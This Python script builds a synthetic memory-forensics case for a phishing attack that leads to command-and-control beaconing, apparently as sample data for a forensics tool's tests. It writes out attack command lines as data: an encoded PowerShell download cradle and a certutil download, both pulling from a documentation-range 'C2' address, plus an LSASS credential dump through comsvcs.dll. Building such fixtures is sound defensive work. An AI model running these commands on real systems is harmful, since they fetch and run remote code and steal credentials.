"""Generate the synthetic sample case used in the README, tests and CI.

Scenario (all data is fabricated, IPs are RFC 5737 documentation addresses):
a user opens a malicious Word attachment from Outlook, Word launches an
encoded PowerShell download cradle, the payload injects into rundll32 which
beacons to a C2 server on port 4444, dumps LSASS with comsvcs.dll, drops a
fake svchost.exe in AppData and hides a process from the active list.

    python samples/make_sample.py
"""

import base64
import json
from pathlib import Path

OUT = Path(__file__).parent / "case-phish-c2"
C2 = "203.0.113.45"


def t(minute: int, second: int = 0) -> str:
    return f"2026-11-03T14:{minute:02d}:{second:02d}+00:00"


def proc(pid, ppid, name, minute, second=0, exit_time=None):
    return {"PID": pid, "PPID": ppid, "ImageFileName": name, "Offset(V)": 0xFFFF0000 + pid,
            "Threads": 4, "Handles": 120, "SessionId": 1, "Wow64": False,
            "CreateTime": t(minute, second), "ExitTime": exit_time, "File output": "Disabled"}


payload = f"IEX (New-Object Net.WebClient).DownloadString('http://{C2}/stage2.ps1')"
encoded = base64.b64encode(payload.encode("utf-16-le")).decode()

pslist = [
    proc(4, 0, "System", 0), proc(340, 4, "smss.exe", 0, 1), proc(432, 340, "csrss.exe", 0, 2),
    proc(508, 340, "wininit.exe", 0, 2), proc(560, 340, "winlogon.exe", 0, 2),
    proc(640, 508, "services.exe", 0, 3), proc(652, 508, "lsass.exe", 0, 3),
    proc(780, 640, "svchost.exe", 0, 4), proc(912, 640, "svchost.exe", 0, 4),
    proc(2140, 2100, "explorer.exe", 1, 10), proc(3020, 2140, "chrome.exe", 2, 0),
    proc(3300, 2140, "OUTLOOK.EXE", 2, 30), proc(4120, 3300, "WINWORD.EXE", 9, 12),
    proc(4388, 4120, "powershell.exe", 9, 15), proc(4560, 4388, "certutil.exe", 9, 18),
    proc(4700, 4388, "rundll32.exe", 9, 21), proc(4512, 4388, "rundll32.exe", 11, 2),
    proc(4620, 4388, "svchost.exe", 12, 40),
]
# psscan finds everything in pslist plus a hidden process and an exited one.
psscan = pslist + [proc(4800, 4700, "update.exe", 13, 5),
                   proc(4555, 4388, "conhost.exe", 9, 15, exit_time=t(9, 16))]

cmdline = [
    {"PID": 4120, "Process": "WINWORD.EXE",
     "Args": r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\jdoe\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q4_Invoice.docm"'},
    {"PID": 4388, "Process": "powershell.exe",
     "Args": f"powershell.exe -nop -w hidden -enc {encoded}"},
    {"PID": 4560, "Process": "certutil.exe",
     "Args": rf"certutil.exe -urlcache -split -f http://{C2}/msupd.dll C:\Users\jdoe\AppData\Local\Temp\msupd.dll"},
    {"PID": 4700, "Process": "rundll32.exe",
     "Args": r"rundll32.exe C:\Users\jdoe\AppData\Local\Temp\msupd.dll,Start"},
    {"PID": 4512, "Process": "rundll32.exe",
     "Args": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 652 C:\Users\Public\l.dmp full"},
    {"PID": 4620, "Process": "svchost.exe", "Args": r"C:\Users\jdoe\AppData\Roaming\svchost.exe -k netsvc"},
    {"PID": 780, "Process": "svchost.exe", "Args": r"C:\Windows\system32\svchost.exe -k DcomLaunch"},
    {"PID": 3020, "Process": "chrome.exe", "Args": r'"C:\Program Files\Google\Chrome\Application\chrome.exe"'},
]

dlllist = [
    {"PID": 652, "Process": "lsass.exe", "Base": 0x7FF600000000, "Size": 0x10000, "Name": "lsass.exe",
     "Path": r"C:\Windows\System32\lsass.exe", "LoadTime": t(0, 3)},
    {"PID": 780, "Process": "svchost.exe", "Base": 0x7FF610000000, "Size": 0x10000, "Name": "svchost.exe",
     "Path": r"C:\Windows\System32\svchost.exe", "LoadTime": t(0, 4)},
    {"PID": 4620, "Process": "svchost.exe", "Base": 0x400000, "Size": 0x30000, "Name": "svchost.exe",
     "Path": r"C:\Users\jdoe\AppData\Roaming\svchost.exe", "LoadTime": t(12, 40)},
    {"PID": 4700, "Process": "rundll32.exe", "Base": 0x7FF620000000, "Size": 0x10000, "Name": "rundll32.exe",
     "Path": r"C:\Windows\System32\rundll32.exe", "LoadTime": t(9, 21)},
    {"PID": 4700, "Process": "rundll32.exe", "Base": 0x180000000, "Size": 0x20000, "Name": "msupd.dll",
     "Path": r"C:\Users\jdoe\AppData\Local\Temp\msupd.dll", "LoadTime": t(9, 21)},
]

malfind = [
    {"PID": 4700, "Process": "rundll32.exe", "Start VPN": "0x2a40000", "End VPN": "0x2a5ffff",
     "Tag": "VadS", "Protection": "PAGE_EXECUTE_READWRITE", "CommitCharge": 32, "PrivateMemory": 1,
     "Hexdump": "4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00", "Disasm": "dec ebp; pop edx; nop"},
    {"PID": 3020, "Process": "chrome.exe", "Start VPN": "0x1f00000", "End VPN": "0x1f0ffff",
     "Tag": "VadS", "Protection": "PAGE_EXECUTE_READWRITE", "CommitCharge": 16, "PrivateMemory": 1,
     "Hexdump": "55 48 89 e5 48 83 ec 20 48 8b 45 10 48 89 c1 e8", "Disasm": "push rbp; mov rbp, rsp"},
]

netscan = [
    {"Offset": 1, "Proto": "TCPv4", "LocalAddr": "10.0.5.23", "LocalPort": 49710,
     "ForeignAddr": "198.51.100.20", "ForeignPort": 443, "State": "ESTABLISHED",
     "PID": 3020, "Owner": "chrome.exe", "Created": t(2, 5)},
    {"Offset": 2, "Proto": "TCPv4", "LocalAddr": "10.0.5.23", "LocalPort": 49802,
     "ForeignAddr": C2, "ForeignPort": 80, "State": "CLOSED",
     "PID": 4388, "Owner": "powershell.exe", "Created": t(9, 16)},
    {"Offset": 3, "Proto": "TCPv4", "LocalAddr": "10.0.5.23", "LocalPort": 49815,
     "ForeignAddr": C2, "ForeignPort": 4444, "State": "ESTABLISHED",
     "PID": 4700, "Owner": "rundll32.exe", "Created": t(9, 25)},
    {"Offset": 4, "Proto": "TCPv4", "LocalAddr": "0.0.0.0", "LocalPort": 135,
     "ForeignAddr": "0.0.0.0", "ForeignPort": 0, "State": "LISTENING",
     "PID": 912, "Owner": "svchost.exe", "Created": t(0, 5)},
]

if __name__ == "__main__":
    OUT.mkdir(parents=True, exist_ok=True)
    for name, rows in {"pslist": pslist, "psscan": psscan, "cmdline": cmdline, "dlllist": dlllist,
                       "malfind": malfind, "netscan": netscan}.items():
        (OUT / f"windows.{name}.json").write_text(json.dumps(rows, indent=2), encoding="utf-8")
    print(f"Wrote sample case to {OUT}")
